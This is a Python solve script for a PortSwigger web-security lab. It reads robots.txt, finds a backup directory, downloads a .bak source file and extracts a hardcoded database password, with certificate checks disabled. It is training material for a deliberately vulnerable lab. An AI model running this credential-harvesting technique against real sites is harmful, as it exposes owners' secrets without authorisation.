#!/usr/bin/env python3
"""
Solve script for PortSwigger Lab: Source code disclosure via backup files.

Reads robots.txt to find the backup directory, fetches the backup source file,
and extracts the hardcoded database password.
"""

import argparse
import re
import requests
import urllib3

urllib3.disable_warnings()


def get_backup_path(lab_host: str) -> str:
    resp = requests.get(f"https://{lab_host}/robots.txt", verify=False)
    match = re.search(r'Disallow:\s*(\S+)', resp.text)
    return match.group(1) if match else "/backup"


def find_backup_file(lab_host: str, directory: str) -> str:
    resp = requests.get(f"https://{lab_host}{directory}", verify=False)
    match = re.search(r'href=["\']([^"\']+\.bak)["\']', resp.text)
    if match:
        return match.group(1)
    match = re.search(r'href=["\']([^"\']+)["\']', resp.text)
    return match.group(1) if match else None


def extract_password(source: str) -> str:
    match = re.search(r'password=([^\s"&\']+)', source)
    return match.group(1) if match else None


def exploit(lab_host: str) -> str:
    backup_dir = get_backup_path(lab_host)
    print(f"[*] Backup directory from robots.txt: {backup_dir}")

    backup_file = find_backup_file(lab_host, backup_dir)
    if not backup_file:
        return "Could not find backup file in directory listing."

    print(f"[*] Fetching backup file: {backup_file}")
    resp = requests.get(f"https://{lab_host}{backup_file}", verify=False)
    password = extract_password(resp.text)
    return password or f"Password not found.\n{resp.text[:500]}"


def main():
    parser = argparse.ArgumentParser(
        description="Extract DB password from backup source file via robots.txt"
    )
    parser.add_argument("lab_host", help="Lab hostname (e.g. LAB-ID.web-security-academy.net)")
    args = parser.parse_args()

    password = exploit(args.lab_host)
    print(f"[+] Database password: {password}")
    print("[*] Submit this value to solve the lab.")


if __name__ == "__main__":
    main()
